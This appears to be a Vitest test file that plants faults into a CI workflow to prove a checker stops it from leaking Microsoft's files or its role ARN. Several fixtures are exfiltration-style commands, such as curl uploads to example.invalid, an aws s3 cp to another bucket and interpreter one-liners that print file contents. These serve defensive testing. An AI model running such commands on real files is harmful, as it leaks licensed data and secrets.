import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { findWorkflowProblems } from './oracle-workflow.mjs';

// ADR 0018: the `oracle` workflow must not send Microsoft's files anywhere. The first group proves the check goes red
// on planted faults (each starts from the real workflow, so the fixture is the file itself plus one edit); the last
// runs it on the real file. Only .github/workflows/oracle.yml is read.
const real = readFileSync('.github/workflows/oracle.yml', 'utf8');
const withStep = (run: string) => real.replace('      - name: Delete the files', `      - name: Planted\n        run: ${run}\n      - name: Delete the files`);

describe('findWorkflowProblems', () => {
  it('accepts the real workflow', () => {
    expect(findWorkflowProblems(real)).toEqual([]);
  });

  it('ignores a banned word inside a comment', () => {
    expect(findWorkflowProblems(`# upload-artifact, actions/cache, cache: npm\n${real}`)).toEqual([]);
  });

  const planted: [string, string, RegExp][] = [
    ['upload-artifact', withStep('echo x').replace('run: echo x', 'uses: actions/upload-artifact@v7'), /upload-artifact/],
    ['actions/cache', withStep('echo x').replace('run: echo x', 'uses: actions/cache@v5'), /cache/],
    ['a cache: key', real.replace('        with:\n          persist-credentials: false', '        with:\n          cache: npm\n          persist-credentials: false'), /cache/],
    ['buildx cache-to', real.replace('docker build --platform', 'docker build --cache-to type=gha --platform'), /cache/],
    ['set -x', real.replace('set -euo pipefail', 'set -euxo pipefail'), /tracing/],
    ['cat of a file', withStep('cat "$ORACLE_DIR/NIBBLES.BAS"'), /prints or copies/],
    ['tee of a file', withStep('cat x | tee "$ORACLE_DIR/QBASIC.EXE"'), /prints or copies/],
    ['aws s3 cp upload', withStep('aws s3 cp "$ORACLE_DIR/NIBBLES.BAS" s3://other-bucket/x'), /upload/],
    ['aws s3 cp upload with an option', withStep('aws s3 cp --quiet "$ORACLE_DIR/NIBBLES.BAS" s3://other-bucket/x'), /upload/],
    ['curl -T upload', withStep('curl -T "$ORACLE_DIR/NIBBLES.BAS" https://example.invalid/x'), /upload/],
    ['curl --upload-file', withStep('curl --upload-file "$ORACLE_DIR/QBASIC.EXE" https://example.invalid/x'), /upload/],
    ['curl form post', withStep('curl -F "f=@$ORACLE_DIR/QBASIC.EXE" https://example.invalid/x'), /upload/],
    ['gh release upload', withStep('gh release upload 0.1.0 "$ORACLE_DIR/NIBBLES.BAS"'), /upload/],
    ['a python print', withStep('python3 -c "print(open(\'$ORACLE_DIR/NIBBLES.BAS\').read())"'), /interpreter/],
    ['a node print', withStep('node -e "console.log(require(\'fs\').readFileSync(process.env.ORACLE_DIR))"'), /interpreter/],
    ['bash -x', withStep('bash -x oracle/run-probe.sh /work /repo'), /tracing/],
    ['sh -ex', withStep('sh -ex oracle/run-probe.sh /work /repo'), /tracing/],
    ['set -o xtrace', real.replace('set -euo pipefail', 'set -eu -o xtrace'), /tracing/],
    ['the runner context in the job env', real.replace('    env:\n', '    env:\n      ORACLE_DIR: ${{ runner.temp }}/x\n'), /runner context/],
    ['the role ARN read from a variable', real.replaceAll('secrets.ORACLE_ROLE_ARN', 'vars.ORACLE_ROLE_ARN'), /ORACLE_ROLE_ARN/],
    ['the role ARN not masked', real.replaceAll('add-mask::', 'x::'), /mask/],
    ['the role ARN echoed', withStep('echo "role is $ORACLE_ROLE_ARN"'), /echo/],
    ['a job that also runs for Dependabot', real.replace(/\s+&& github\.event\.pull_request\.user\.login != 'dependabot\[bot\]'/, ''), /Dependabot/],
    ['a job that also runs for a fork', real.replace(' == github.repository', ' != \'\''), /fork/],
    ['docker push', withStep('docker push oracle-probe'), /registry/],
    ['pull_request_target', real.replace('  pull_request:\n', '  pull_request_target:\n'), /pull_request_target/],
    ['a second id-token line', real.concat('\n  other:\n    permissions:\n      id-token: write\n'), /id-token/],
    ['a branches filter', real.replace('  pull_request:\n', '  pull_request:\n    branches: [main]\n'), /branches/],
    ['workflow_dispatch', real.replace('  pull_request:\n', '  workflow_dispatch:\n  pull_request:\n'), /trust/],
    ['a renamed job', real.replace('\n  oracle:\n', '\n  verify:\n'), /job named exactly oracle/],
  ];
  it.each(planted)('rejects %s', (_name, text, expected) => {
    expect(findWorkflowProblems(text).join('\n')).toMatch(expected);
  });
});

describe('the workflow on disk', () => {
  it('is clean', () => {
    expect(findWorkflowProblems(real)).toEqual([]);
  });
});
